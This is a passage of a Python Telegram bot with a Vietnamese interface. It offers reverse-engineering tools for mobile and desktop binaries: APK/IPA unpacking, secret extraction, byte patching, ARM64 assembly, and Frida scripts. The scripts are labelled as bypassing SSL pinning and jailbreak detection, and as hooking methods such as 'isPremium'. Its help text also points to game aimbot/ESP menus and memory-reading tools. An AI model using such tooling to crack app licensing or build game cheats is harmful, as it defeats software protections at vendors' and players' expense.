    path = Path(raw) if raw else await _need_file(message)
    if not path:
        return
    if not Path(path).exists():
        return await send_html(message.chat.id, f"❌ không thấy <code>{html_escape(str(path))}</code>")
    status = await bot.send_message(message.chat.id, "🤖 đang soi APK…")
    try:
        text = await asyncio.to_thread(apk_scan, Path(path),
                                       user_dir(message.from_user.id) / f"apk_{int(time.time())}")
    except Exception as exc:  # noqa: BLE001
        text = f"❌ {type(exc).__name__}: {exc}"
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id, code_block(text, 3900))


# [CRACK-REMOVED] @dp.message(Command("secrets"))
async def cmd_secrets(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await launch(message.chat.id, message.from_user.id, "🔑 Secret scan", "analyze",
                 {"mode": "secrets", "path": str(path)})


@dp.message(Command("strings"))
async def cmd_strings(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await launch(message.chat.id, message.from_user.id, "🔤 Strings", "analyze",
                 {"mode": "strings", "path": str(path)})


@dp.message(Command("unpack"))
async def cmd_unpack(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await launch(message.chat.id, message.from_user.id, "📦 Giải nén IPA", "analyze",
                 {"mode": "unpack", "path": str(path)})


@dp.message(Command("patch"))
async def cmd_patch(message: Message, command: CommandObject, state: FSMContext) -> None:
    path = await _need_file(message)
    if not path:
        return
    args = (command.args or "").split()
    if len(args) >= 2:
        try:
            offset = parse_int(args[0])
            new = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", args[1]))
        except Exception:  # noqa: BLE001
            return await send_html(message.chat.id, "Cú pháp: <code>/patch 0x1234 deadbeef</code>")
        try:
            res = await asyncio.to_thread(patch_file, path, offset, new)
            await send_html(
                message.chat.id,
                f"✅ Đã vá <code>{path.name}</code>\n"
                f"offset {res['offset']}\n{before_block(res['before'], res['after'])}",
            )
        except Exception as exc:  # noqa: BLE001
            await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")
        return
    await state.set_state(PatchFlow.offset)
    await send_html(message.chat.id, "Nhập offset (hex, ví dụ <code>0x1a2b3c</code>):")


def before_block(before: str, after: str) -> str:
    return (
        f"<pre>trước: {before}\n"
        f"sau  : {after}</pre>"
    )


@dp.message(PatchFlow.offset, F.text, ~F.text.startswith("/"))
async def fsm_patch_offset(message: Message, state: FSMContext) -> None:
    try:
        offset = parse_int(message.text)
    except Exception:  # noqa: BLE001
        offset = -1
    if offset < 0:
        return await send_html(message.chat.id, "❌ Offset không hợp lệ.")
    await state.update_data(offset=offset)
    await state.set_state(PatchFlow.data)
    await send_html(message.chat.id, "Nhập bytes mới (hex, ví dụ <code>20008052c0035fd6</code>):")


@dp.message(PatchFlow.data, F.text, ~F.text.startswith("/"))
async def fsm_patch_data(message: Message, state: FSMContext) -> None:
    data = await state.get_data()
    await state.clear()
    path = _current_file(message.from_user.id)
    if not path:
        return await send_html(message.chat.id, "📎 File đã mất, gửi lại nhé.")
    try:
        new = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", message.text or ""))
    except Exception:  # noqa: BLE001
        return await send_html(message.chat.id, "❌ Hex không hợp lệ.")
    try:
        res = await asyncio.to_thread(patch_file, path, int(data.get("offset") or 0), new)
        await send_html(message.chat.id,
                        f"✅ Đã vá <code>{html_escape(path.name)}</code> tại {res['offset']}\n"
                        + before_block(res["before"], res["after"]))
        await send_doc(message.chat.id, path, "📦 File đã patch")
    except Exception as exc:  # noqa: BLE001
        await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")


@dp.message(Command("disasm"))
async def cmd_disasm(message: Message, command: CommandObject) -> None:
    path = await _need_file(message)
    if not path:
        return
    args = (command.args or "").split()
    offset = parse_int(args[0]) if args else 0
    size = parse_int(args[1], 96) if len(args) > 1 else 96
    try:
        text = await asyncio.to_thread(disassemble_bytes, path, offset, size)
    except Exception as exc:  # noqa: BLE001
        return await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")
    await send_html(message.chat.id, code_block(text))


@dp.message(Command("asm"))
async def cmd_asm(message: Message, command: CommandObject, state: FSMContext) -> None:
    asm = (command.args or "").strip()
    if not asm:
        await state.set_state(AsmFlow.code)
        return await send_html(
            message.chat.id,
            "Nhập asm (arm64 mặc định), ví dụ:\n<code>mov w0, #1; ret</code>",
        )
    await do_asm(message, asm)


async def do_asm(message: Message, asm: str) -> None:
    arch = "arm64"
    if asm.lower().startswith("arch="):
        head, _, rest = asm.partition(" ")
        arch = head.split("=", 1)[1]
        asm = rest
    try:
        raw = await asyncio.to_thread(assemble_asm, asm, arch)
    except Exception as exc:  # noqa: BLE001
        return await send_html(message.chat.id, f"❌ {html_escape(str(exc))}")
    await send_html(message.chat.id, f"<b>{arch}</b>\n<code>{raw.hex()}</code>\n{len(raw)} bytes")


@dp.message(AsmFlow.code, F.text, ~F.text.startswith("/"))
async def fsm_asm(message: Message, state: FSMContext) -> None:
    await state.clear()
    await do_asm(message, message.text.strip())


@dp.message(Command("build"))
async def cmd_build(message: Message, command: CommandObject) -> None:
    path = await _need_file(message)
    if not path:
        return
    target = (command.args or "").strip().lower() or "exe"
    if target not in ("exe", "dll", "so", "none"):
        return await send_html(message.chat.id, "Cú pháp: <code>/build exe</code> · dll · so")
    await launch(message.chat.id, message.from_user.id, f"🔨 Build {path.name} → .{target}",
                 "build_upload", {"path": str(path), "target": target})


def _uptime_human(seconds: float) -> str:
    seconds = max(0, int(seconds))
    d, rem = divmod(seconds, 86400)
    h, rem = divmod(rem, 3600)
    m, _ = divmod(rem, 60)
    if d:
        return f"{d}d {h}h {m}m"
    if h:
        return f"{h}h {m}m"
    return f"{m}m"


def status_report(user_id: int) -> str:
    """Dựng báo cáo /status — toàn số liệu thật, không câu chung chung."""
    now = time.time()
    providers = get_providers()
    ok_count = sum(1 for p in providers if PROVIDER_HEALTH.get(p.name, {}).get("ok"))
    lines: List[str] = [
        f"<b>📊 V89 {VERSION} — trạng thái thật</b>",
        f"⏱ Uptime: <b>{_uptime_human(now - BOOT_TS)}</b> · agent mode: <b>{AGENT_MODE}</b>",
    ]

    # ── provider ──
    if not providers:
        lines.append("\n<b>🔌 LLM provider</b>\n  ❌ chưa có key nào trong .env")
    else:
        lines.append(f"\n<b>🔌 LLM provider ({ok_count}/{len(providers)} sống)</b>")
        lines.extend(provider_health_line(p.name) for p in providers)
        if LAST_PROVIDER_ERROR:
            lines.append(f"  ⚠️ lỗi gần nhất: <code>{html_escape(truncate(LAST_PROVIDER_ERROR, 110))}</code>")
        if not PROVIDER_HEALTH:
            lines.append("  <i>(chưa probe — gõ</i> <code>/status probe</code> <i>để kiểm tra ngay)</i>")

    # ── RAG ──
    lines.append(f"\n<b>🧠 RAG</b>\n  backend: <b>{RAG_BACKEND}</b> · dir <code>{html_escape(str(CHROMA_DIR))}</code>")
    with contextlib.suppress(Exception):
        rows = db_all("SELECT COUNT(*) AS n FROM rag_chunks WHERE user_id=?", (int(user_id),))
        lines.append(f"  chunk của bạn: <b>{int(rows[0]['n'])}</b>")

    # ── task ──
    mine = [t for t in TASKS.values() if t.user_id == user_id]
    running = [t for t in mine if t.status == "running"]
    all_running = sum(1 for t in TASKS.values() if t.status == "running")
    lines.append(f"\n<b>⚙️ Task</b>\n  đang chạy: <b>{len(running)}</b> của bạn "
                 f"({all_running} toàn bot) · nặng song song: {heavy_running(user_id)}/{MAX_HEAVY_PER_USER or '∞'}")
    for t in running[:5]:
        lines.append(f"  · <code>{t.tid}</code> {html_escape(truncate(t.title, 34))} "
                     f"— {t.pct}% — {html_escape(truncate(t.stage, 40))}")

    # ── quota ──
    used = quota_used(user_id)
    left = quota_left(user_id)
    if left < 0:
        quota_txt = f"<b>{used}</b> lượt hôm nay · <i>không giới hạn</i>"
    else:
        quota_txt = f"<b>{used}/{DAILY_QUOTA}</b> lượt hôm nay · còn <b>{left}</b>"
    lines.append(f"\n<b>🚦 Hạn mức</b>\n  {quota_txt}")
    breakdown = quota_breakdown(user_id)
    if breakdown:
        lines.append("  " + " · ".join(f"{k}: {n}" for k, n in breakdown[:6]))

    # ── đĩa + toolchain ──
    with contextlib.suppress(Exception):
        du = shutil.disk_usage(str(BASE))
        lines.append(f"\n<b>💽 Đĩa</b>\n  còn <b>{human_bytes(du.free)}</b> / {human_bytes(du.total)} "
                     f"· workspace <code>{html_escape(str(BASE))}</code>")
        ws_size = 0
        for path in BASE.rglob("*"):
            with contextlib.suppress(Exception):
                if path.is_file():
                    ws_size += path.stat().st_size
        lines.append(f"  workspace dùng: <b>{human_bytes(ws_size)}</b>")
    tools = detect_toolchains()
    have_tools = [t.key for t in tools if t.cmd]
    lines.append(f"\n<b>🧰 Toolchain</b>\n  {len(have_tools)}/{len(tools)}: "
                 + (" ".join(f"<code>{k}</code>" for k in have_tools) or "chưa có"))

    # ── lần build gần nhất + phụ trợ ──
    last = LAST_RESULT.get(user_id)
    if isinstance(last, dict) and last:
        lines.append(f"\n<b>📦 Build gần nhất</b>\n  {html_escape(str(last.get('language')))} → "
                     f"{html_escape(str(last.get('target')))}")
        if last.get("artifact"):
            lines.append(f"  artifact: <code>{html_escape(str(last['artifact']))}</code>")
        if last.get("zip"):
            lines.append(f"  source: <code>{html_escape(str(last['zip']))}</code>")
    lines.append(f"\n<b>🔧 Phụ trợ</b>\n  self-mod: {'on' if SELFMOD_ENABLED else 'off'}"
                 f" · state SQLite: {'on' if PERSIST_STATE else 'off'}"
                 f" · context limit: {CFG.context_token_limit} token"
                 f" · quota: {'on' if QUOTA_ENABLED else 'off'}")
    return "\n".join(lines)


@dp.message(Command("status"))
async def cmd_status(message: Message) -> None:
    arg = ((message.text or "").split() + ["", ""])[1].lower()
    if arg in ("probe", "refresh", "check", "kiểm", "kiem"):
        notice = await bot.send_message(message.chat.id, "🔌 Đang gọi /models từng provider…")
        try:
            if not get_providers():
                await send_html(message.chat.id, "❌ Chưa có key LLM nào trong .env")
                return
            await probe_providers(force=True)
        except TaskCancelled:
            raise
        except Exception as exc:  # noqa: BLE001
            await send_html(message.chat.id, f"❌ probe lỗi: <code>{html_escape(str(exc)[:200])}</code>")
            return
        finally:
            with contextlib.suppress(Exception):
                await bot.delete_message(message.chat.id, notice.message_id)
    # ── [AGENT-MODE] thêm trạng thái agent / pending / workspace ─────────────
    extra = []
    try:
        cid = str(message.chat.id)
        st = vip_memory.store() if vip_memory is not None else None
        if st is not None:
            await st.init()
            prefs = await st.get_prefs(cid)
            extra.append(f"🧠 effort=<b>{html_escape(str(prefs.get('effort') or vip_default_effort()))}</b>"
                         f" · quiet=<b>{'on' if prefs.get('quiet') else 'off'}</b>"
                         f" · model=<b>{html_escape(str(prefs.get('model') or 'auto'))}</b>")
            pend = await vip_memory.get_pending(cid)
            extra.append("🧷 pending: <b>" + html_escape(str((pend or {}).get("action") or "không có")) + "</b>")
        running = vip_task_registry.is_running(cid) if vip_task_registry is not None else False
        extra.append(f"🤖 agent: <b>{'đang chạy' if running else 'rảnh'}</b>")
        ws = Path(str(WORKSPACE_DIR)) / cid
        nfiles = sum(1 for _ in ws.rglob("*") if _.is_file()) if ws.exists() else 0
        extra.append(f"📂 workspace: <b>{nfiles}</b> file")
    except Exception:  # noqa: BLE001
        pass
    body = status_report(message.from_user.id)
    if extra:
        body += "\n\n<b>🤖 Agent</b>\n" + "\n".join(extra)
    await send_html(message.chat.id, body)


@dp.message(Command("quota"))
async def cmd_quota(message: Message) -> None:
    uid = message.from_user.id
    used = quota_used(uid)
    left = quota_left(uid)
    lines = ["<b>🚦 Hạn mức hôm nay</b>"]
    if left < 0:
        lines.append(f"Không giới hạn · đã dùng <b>{used}</b> lượt")
    else:
        bar = progress_bar(100.0 * min(used, DAILY_QUOTA) / max(1, DAILY_QUOTA))
        lines.append(f"<code>{bar}</code>")
        lines.append(f"Đã dùng <b>{used}/{DAILY_QUOTA}</b> · còn <b>{left}</b> lượt")
    breakdown = quota_breakdown(uid)
    if breakdown:
        lines.append("\n<b>Theo loại</b>")
        lines.extend(f"  · {html_escape(k)}: {n}" for k, n in breakdown[:8])
    lines.append(f"\nTask nặng song song: <b>{heavy_running(uid)}/{MAX_HEAVY_PER_USER or '∞'}</b>")
    lines.append(f"\n<i>Reset 0h (giờ máy). Đổi hạn mức: DAILY_QUOTA_PER_USER trong .env "
                 f"(0 = không giới hạn).</i>")
    await send_html(message.chat.id, "\n".join(lines))


# ═══════════════════════════════════════════════════════════════════════════════
# 21. FRIDA
# ═══════════════════════════════════════════════════════════════════════════════
FRIDA_KB = InlineKeyboardMarkup(
    inline_keyboard=[
        [
            InlineKeyboardButton(text="🔐 SSL Pinning", callback_data="fr:ssl"),
            InlineKeyboardButton(text="🕵️ JB/Root check", callback_data="fr:jb"),
        ],
        [
            InlineKeyboardButton(text="📋 Class dump", callback_data="fr:dump"),
            InlineKeyboardButton(text="🪝 Hook method", callback_data="fr:hook"),
        ],
        [
            InlineKeyboardButton(text="🧩 Patch offset runtime", callback_data="fr:patch"),
            InlineKeyboardButton(text="💉 Inject vào IPA", callback_data="fr:inject"),
        ],
    ]
)


# [CRACK-REMOVED] @dp.message(Command("frida"))
async def cmd_frida(message: Message) -> None:
    await send_html(
        message.chat.id,
        "<b>📜 Frida Studio</b>\nChọn script hoặc dùng lệnh:\n"
        "<code>/frida_ssl</code> · <code>/frida_jb</code> · <code>/frida_dump</code> · "
        "<code>/frida_hook &lt;Class&gt; &lt;method&gt;</code>",
        FRIDA_KB,
    )


async def _send_script(chat_id: int, name: str, code: str, caption: str) -> None:
    await bot.send_document(
        chat_id=chat_id,
        document=BufferedInputFile(code.encode("utf-8"), filename=name),
        caption=caption,
    )


@dp.message(Command("frida_ssl"))
async def cmd_frida_ssl(message: Message) -> None:
    await _send_script(message.chat.id, "v89_ssl.js", FRIDA_SSL,
                       "🔐 Bypass SSL pinning (iOS + Android)")


@dp.message(Command("frida_jb"))
async def cmd_frida_jb(message: Message) -> None:
    await _send_script(message.chat.id, "v89_jb.js", FRIDA_JB,
                       "🕵️ Bypass jailbreak / root detection")


@dp.message(Command("frida_dump"))
async def cmd_frida_dump(message: Message) -> None:
    await _send_script(message.chat.id, "v89_dump.js", FRIDA_DUMP,
                       "📋 Dump class + method (ObjC & Java)")


@dp.message(Command("frida_hook"))
async def cmd_frida_hook(message: Message, command: CommandObject, state: FSMContext) -> None:
    args = (command.args or "").split()
    if len(args) >= 2:
        code = frida_hook_method(args[0], args[1])
        return await _send_script(message.chat.id, "v89_hook.js", code,
                                  f"🪝 Hook {args[0]} -{args[1]}")
    await state.set_state(HookFlow.cls)
    await send_html(message.chat.id, "Tên class? (VD: <code>LicenseManager</code>)")


@dp.message(HookFlow.cls, F.text, ~F.text.startswith("/"))
async def fsm_hook_cls(message: Message, state: FSMContext) -> None:
    await state.update_data(cls=(message.text or "").strip())
    await state.set_state(HookFlow.method)
    await send_html(message.chat.id, "Tên method? (VD: <code>isPremium</code>)")


@dp.message(HookFlow.method, F.text, ~F.text.startswith("/"))
async def fsm_hook_method(message: Message, state: FSMContext) -> None:
    data = await state.get_data()
    await state.clear()
    code = frida_hook_method(data.get("cls", "AppDelegate"), (message.text or "").strip())
    await _send_script(message.chat.id, "v89_hook.js", code,
                       f"🪝 Hook {data.get('cls')} -{(message.text or '').strip()}")


# ═══════════════════════════════════════════════════════════════════════════════
# 22. TEMPLATES
# ═══════════════════════════════════════════════════════════════════════════════
# [CRACK-REMOVED] @dp.message(Command("tpl"))
async def cmd_tpl(message: Message) -> None:
    rows = [
        [InlineKeyboardButton(text=v["label"], callback_data=f"tpl:{k}")]
        for k, v in TEMPLATES.items()
    ]
    rows.append([InlineKeyboardButton(text="⚡ Sinh code mới bằng AI", callback_data="act:code")])
    await send_html(
        message.chat.id,
        "<b>🧰 Template có sẵn (build được ngay)</b>\n"
        "Bấm để lấy source + tự biên dịch trên server.",
        InlineKeyboardMarkup(inline_keyboard=rows),
    )


@dp.callback_query(F.data.startswith("tpl:"))
async def cb_tpl(callback: CallbackQuery) -> None:
    key = (callback.data or "").split(":", 1)[1]
    tpl = TEMPLATES.get(key)
    if not tpl:
        return await callback.answer("Template không tồn tại", show_alert=True)
    await callback.answer("Đang chuẩn bị…")
    uid = callback.from_user.id
    chat_id = callback.message.chat.id if callback.message else callback.from_user.id
    root = BUILD_DIR / str(uid) / f"tpl_{key}_{int(time.time())}"
    root.mkdir(parents=True, exist_ok=True)
    entry = root / str(tpl["entry"])
    entry.write_text(str(tpl["code"]), "utf-8")
    if str(tpl["target"]) == "none":
        await send_doc(chat_id, entry, f"{tpl['label']}")
        return
    await launch(chat_id, uid, f"🔨 Build {tpl['label']}", "build_upload",
                 {"path": str(entry), "target": str(tpl["target"])})


# ═══════════════════════════════════════════════════════════════════════════════
# 23. SNIPPETS
# ═══════════════════════════════════════════════════════════════════════════════
@dp.message(Command("save"))
async def cmd_save(message: Message, command: CommandObject) -> None:
    name = (command.args or "").strip() or f"snip_{int(time.time())}"
    last = LAST_RESULT.get(message.from_user.id)
    if not last or not Path(str(last.get("root", ""))).exists():
        return await send_html(message.chat.id, "Chưa có code nào để lưu. Gõ /code trước đã.")
    root = Path(str(last["root"]))
    parts: List[str] = []
    for item in sorted(root.rglob("*")):
        if item.is_file() and item.suffix in LANG_EXT.values():
            parts.append(f"// ── {item.relative_to(root).as_posix()} ──\n{item.read_text('utf-8', 'replace')}")
    if not parts:
        return await send_html(message.chat.id, "Không thấy file source để lưu.")
    code = "\n\n".join(parts)
    add_snippet(message.from_user.id, name, str(last.get("language") or "mixed"), code)
    await send_html(message.chat.id, f"💾 Đã lưu snippet <b>{html_escape(name)}</b> ({human_bytes(len(code))})")


@dp.message(Command("snippets"))
async def cmd_snippets(message: Message) -> None:
    rows = list_snippets(message.from_user.id)
    if not rows:
        return await send_html(message.chat.id, "🗂 Chưa có snippet nào. Dùng /save <tên> sau khi sinh code.")
    kb_rows = [
        [InlineKeyboardButton(
            text=f"{r['name']} · {r['language']} · {human_bytes(r['size'])}",
            callback_data=f"sn:{r['id']}",
        )]
        for r in rows[:9]
    ]
    await send_html(message.chat.id, "<b>🗂 Snippet vault</b>",
                    InlineKeyboardMarkup(inline_keyboard=kb_rows))


@dp.callback_query(F.data.startswith("sn:"))
async def cb_snippet(callback: CallbackQuery) -> None:
    try:
        snippet_id = int((callback.data or "").split(":", 1)[1])
    except Exception:  # noqa: BLE001
        return await callback.answer("ID lỗi", show_alert=True)
    row = get_snippet(callback.from_user.id, snippet_id)
    if not row:
        return await callback.answer("Không thấy snippet", show_alert=True)
    await callback.answer("OK")
    await bot.send_document(
        chat_id=callback.from_user.id,
        document=BufferedInputFile(row["code"].encode("utf-8"),
                                   filename=f"{slugify(row['name'], 24)}.txt"),
        caption=f"💾 {row['name']} · {row['language']}",
    )


# ═══════════════════════════════════════════════════════════════════════════════
# 24. CALLBACKS — task / menu / act
# ═══════════════════════════════════════════════════════════════════════════════
@dp.callback_query(F.data.startswith("t:"))
async def cb_task(callback: CallbackQuery) -> None:
    parts = (callback.data or "").split(":")
    if len(parts) < 3:
        return await callback.answer()
    action, tid = parts[1], parts[2]
    task = TASKS.get(tid)
    if not task:
        return await callback.answer("Task đã hết hạn (bot restart?)", show_alert=True)

    if action == "cancel":
        task.cancel.set()
        return await callback.answer("🛑 Đã gửi lệnh hủy…")

    if action == "retry":
        if task.status == "running":
            return await callback.answer("Đang chạy rồi", show_alert=True)
        await callback.answer("🔁 Chạy lại…")
        await launch(task.chat_id, task.user_id, task.title, task.kind, task.payload)
        return

    if action == "log":
        body = "\n".join(task.lines) or "(chưa có log)"
        await callback.answer("Gửi log…")
        await send_text_as_file(callback.from_user.id, body, f"log_{tid}.txt", "📜 Log task")
        return

    await callback.answer()


@dp.callback_query(F.data.startswith("m:"))
async def cb_menu(callback: CallbackQuery) -> None:
    parts = (callback.data or "").split(":")
    if len(parts) >= 3 and parts[1] == "close":
        await callback.answer("Đã đóng")
        with contextlib.suppress(Exception):
            await callback.message.delete()  # type: ignore[union-attr]
        return
    if len(parts) < 4:
        return await callback.answer()
    _, menu_id, r_idx, c_idx = parts[0], parts[1], parts[2], parts[3]
    row = load_menu(menu_id)
    if not row:
        return await callback.answer("Menu cũ, tạo lại nhé", show_alert=True)
    data = json.loads(row["payload"])
    try:
        btn = data["rows"][int(r_idx)][int(c_idx)]
    except Exception:  # noqa: BLE001
        return await callback.answer("Nút không hợp lệ", show_alert=True)
    await callback.answer("OK")
    action = str(btn.get("action") or "text")
    value = str(btn.get("value") or "")
    if action == "command":
        await send_html(callback.from_user.id, f"👉 Gõ: <code>{html_escape(value)}</code>")
    else:
        await send_plain(callback.from_user.id, value)


FILE_TOOLS_TEXT = """<b>🔬 File tools</b>

<code>/info</code> — thông tin binary (Mach-O/ELF/PE)
<code>/secrets</code> — bóc API key, URL, Firebase, JWT
<code>/strings</code> — xuất toàn bộ strings
<code>/unpack</code> — giải nén IPA → binary
<code>/patch 0x1234 deadbeef</code> — vá byte
<code>/disasm 0x1234 128</code> — disassemble
<code>/asm mov w0,#1; ret</code> — assemble
<code>/build exe</code> — build file nguồn đang giữ"""


@dp.callback_query(F.data.startswith("act:"))
async def cb_act(callback: CallbackQuery) -> None:
    key = (callback.data or "").split(":", 1)[1]
    uid = callback.from_user.id
    chat_id = callback.message.chat.id if callback.message else uid
    await callback.answer()
    if key == "menu":
        await send_html(chat_id, "🎛 Gõ mô tả menu, ví dụ:\n<i>tạo menu gồm Aimbot, ESP và link kênh</i>")
    elif key == "code":
        await send_html(chat_id, "💻 Gõ: <code>/code &lt;yêu cầu&gt;</code>\nVí dụ: <code>/code tool C++ đọc memory game, xuất exe</code>")
    elif key == "project":
        await send_html(chat_id, "📦 Gõ: <code>/project &lt;mô tả dự án&gt;</code>")
    elif key == "doc":
        await send_html(chat_id, "📄 Gõ: <code>/doc &lt;nội dung cần viết&gt;</code>")
    elif key == "tpl":
        await cmd_tpl(callback.message)  # type: ignore[arg-type]
    elif key == "toolchains":
        await cmd_toolchains(callback.message)  # type: ignore[arg-type]
    elif key == "filetools":
        await send_html(chat_id, FILE_TOOLS_TEXT)
    elif key == "frida":
        await send_html(chat_id, "<b>📜 Frida Studio</b>", FRIDA_KB)
    elif key == "snippets":
        await cmd_snippets(callback.message)  # type: ignore[arg-type]
    elif key == "features":
        await send_html(chat_id, FEATURES_TEXT)


@dp.callback_query(F.data.startswith("fr:"))
async def cb_frida(callback: CallbackQuery) -> None:
    key = (callback.data or "").split(":", 1)[1]
    chat_id = callback.from_user.id
    await callback.answer("OK")
    if key == "ssl":
        await _send_script(chat_id, "v89_ssl.js", FRIDA_SSL, "🔐 SSL pinning bypass")
    elif key == "jb":
        await _send_script(chat_id, "v89_jb.js", FRIDA_JB, "🕵️ JB/Root bypass")
    elif key == "dump":
        await _send_script(chat_id, "v89_dump.js", FRIDA_DUMP, "📋 Class dump")
    elif key == "hook":
        await send_html(chat_id, "Gõ: <code>/frida_hook ClassName methodName</code>")
    elif key == "patch":
        await send_html(chat_id, "Gõ dạng: dùng template\n"
                                 "<code>frida_file_patch('App', ['0x1234'])</code> trong script — "
                                 "hoặc gửi offset để mình sinh script.")
    elif key == "inject":
        path = _current_file(callback.from_user.id)
        if not path:
            return await send_html(chat_id, "📎 Gửi file .ipa trước đã.")
        await launch(chat_id, callback.from_user.id, "💉 Inject Frida vào IPA",
                     "frida_inject", {"path": str(path)})


# ═══════════════════════════════════════════════════════════════════════════════
# 25. UPLOAD HANDLERS
# ═══════════════════════════════════════════════════════════════════════════════
def file_keyboard(ext: str) -> InlineKeyboardMarkup:
    if ext in (".cpp", ".cc", ".cxx", ".c", ".cs", ".py", ".lua", ".go", ".rs"):
        return InlineKeyboardMarkup(inline_keyboard=[[
            InlineKeyboardButton(text="🔨 Build .exe", callback_data="bld:exe"),
            InlineKeyboardButton(text="📦 Build .dll", callback_data="bld:dll"),
            InlineKeyboardButton(text="🐧 Build .so", callback_data="bld:so"),
        ]])
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔬 Info", callback_data="ft:info"),
         InlineKeyboardButton(text="🔑 Secrets", callback_data="ft:secrets")],
        [InlineKeyboardButton(text="🔤 Strings", callback_data="ft:strings"),
         InlineKeyboardButton(text="📦 Unpack", callback_data="ft:unpack")],
    ])


@dp.message(F.document)
async def on_document(message: Message) -> None:
    doc = message.document
    if doc is None:
        return
    # [AGENT-MODE] dedup tên+size → báo "TỆP ĐÃ CÓ SẴN" hoặc tải mới → hỏi user
    if vip_uploads is not None:
        try:
            if await vip_uploads.on_document(message, bot):
                return
        except Exception:  # noqa: BLE001
            log.debug("uploads.on_document lỗi", exc_info=True)
    raw_name = doc.file_name or f"upload_{uuid.uuid4().hex[:6]}"
    name = re.sub(r"[^\w.\-]+", "_", raw_name)[:80]
    dest = user_dir(message.from_user.id) / "uploads" / name
    dest.parent.mkdir(parents=True, exist_ok=True)
    # ── [VIP-INTEGRATION] downloader.py: cap TELEGRAM_MAX_FILE_MB + whitelist ──
    if vip_downloader is not None:
        _dl = await vip_downloader.download_telegram(bot, doc, dest.parent,
                                                    max_mb=TELEGRAM_MAX_FILE_MB)
        if not _dl.get("ok"):
            return await send_html(message.chat.id,
                                   "⚠️ " + html_escape(str(_dl.get("error") or "không tải được")))
        dest = Path(_dl.get("path") or dest)
        name = dest.name
        status = None
    else:
        if (doc.file_size or 0) > 200 * 1024 * 1024:
            return await send_html(message.chat.id, "⚠️ File > 200MB, mình không tải nổi.")
        status = await bot.send_message(message.chat.id, "⬇️ Đang tải file…")
        try:
            await bot.download(doc, destination=dest)
        except Exception as exc:  # noqa: BLE001
            return await send_html(message.chat.id, f"❌ Tải lỗi: {html_escape(str(exc))}")
    UPLOADS[message.from_user.id] = dest
    ext = dest.suffix.lower()
    if ext == ".dylib":
        # 4.6: dylib gate — giữ riêng 1 bản để /owngate dùng lại, không bị upload sau đè
        with contextlib.suppress(Exception):
            gate_dir = user_dir(message.from_user.id) / "gate"
            gate_dir.mkdir(parents=True, exist_ok=True)
            shutil.copy(str(dest), str(gate_dir / GATE_DYLIB_NAME))
    with dest.open("rb") as fh:
        head = fh.read(12)
    fmt = detect_format(head)
    text = (
        f"✅ <b>{html_escape(name)}</b>\n"
        f"kích thước: {human_bytes(dest.stat().st_size)}\n"
        f"định dạng: {fmt}\n"
        f"lưu tại: <code>{html_escape(str(dest))}</code>"
    )
    if status is not None:
        with contextlib.suppress(Exception):
            await bot.delete_message(message.chat.id, status.message_id)
    await bot.send_message(message.chat.id, text, reply_markup=file_keyboard(ext))
    if ext == ".ipa":
        await launch(message.chat.id, message.from_user.id, "📦 Giải nén IPA",
                     "analyze", {"mode": "unpack", "path": str(dest)})


@dp.callback_query(F.data == "agent_stop")
async def cb_agent_stop(callback: CallbackQuery) -> None:
    """[AGENT-MODE] nút 🚫 Dừng agent."""
    with contextlib.suppress(Exception):
        await callback.answer("Đang dừng...")
    chat_id = callback.message.chat.id if callback.message else callback.from_user.id
    if vip_task_registry is not None:
        vip_task_registry.cancel(chat_id)
    with contextlib.suppress(Exception):
        await callback.message.edit_reply_markup(reply_markup=None)
    with contextlib.suppress(Exception):
        await bot.send_message(chat_id, "🚫 Đã yêu cầu dừng agent.")


@dp.callback_query(F.data.startswith("bld:"))
async def cb_build(callback: CallbackQuery) -> None:
    target = (callback.data or "").split(":", 1)[1]
    path = _current_file(callback.from_user.id)
    if not path:
        return await callback.answer("Chưa có file nguồn", show_alert=True)
    await callback.answer("Build…")
    chat_id = callback.message.chat.id if callback.message else callback.from_user.id
    await launch(chat_id, callback.from_user.id, f"🔨 Build → .{target}", "build_upload",
                 {"path": str(path), "target": target})


@dp.callback_query(F.data.startswith("ft:"))
async def cb_filetool(callback: CallbackQuery) -> None:
    mode = (callback.data or "").split(":", 1)[1]
    path = _current_file(callback.from_user.id)
    if not path:
        return await callback.answer("Chưa có file", show_alert=True)
    await callback.answer("Chạy…")
    chat_id = callback.message.chat.id if callback.message else callback.from_user.id
    await launch(chat_id, callback.from_user.id, f"🔬 {mode}", "analyze",
                 {"mode": mode, "path": str(path)})


# ═══════════════════════════════════════════════════════════════════════════════
# 26. VISION / VOICE
# ═══════════════════════════════════════════════════════════════════════════════
def _gemini_vision(image_bytes: bytes, mime: str, prompt: str) -> str:
    if not GEMINI_KEY:
        return "Cần GEMINI_API_KEY để phân tích ảnh."
    b64 = base64.b64encode(image_bytes).decode()
    url = ("https://generativelanguage.googleapis.com/v1beta/models/"
           f"gemini-2.0-flash:generateContent?key={GEMINI_KEY}")
    payload = {"contents": [{"parts": [{"text": prompt},
                                       {"inline_data": {"mime_type": mime, "data": b64}}]}]}
    resp = requests.post(url, json=payload, timeout=90)
    if resp.status_code != 200:
        return f"Vision HTTP {resp.status_code}: {resp.text[:200]}"
    try:
        return resp.json()["candidates"][0]["content"]["parts"][0]["text"]
    except Exception:  # noqa: BLE001
        return "Không đọc được phản hồi vision."


def _groq_transcribe(audio: bytes) -> str:
    if not GROQ_KEY:
        return "Cần GROQ_API_KEY để nghe voice."
    resp = requests.post(
        "https://api.groq.com/openai/v1/audio/transcriptions",
        headers={"Authorization": f"Bearer {GROQ_KEY}"},
        files={"file": ("voice.ogg", audio)},
        data={"model": "whisper-large-v3"},
        timeout=120,
    )
    if resp.status_code != 200:
        return f"STT HTTP {resp.status_code}"
    return resp.json().get("text", "")


@dp.message(F.photo)
async def on_photo(message: Message) -> None:
    status = await bot.send_message(message.chat.id, "👁️ Đang xem ảnh…")
    try:
        file_info = await bot.get_file(message.photo[-1].file_id)
        buf = io.BytesIO()
        await bot.download_file(file_info.file_path, buf)
        prompt = message.caption or "Mô tả ảnh này và chỉ ra lỗi/chi tiết kỹ thuật nếu có."
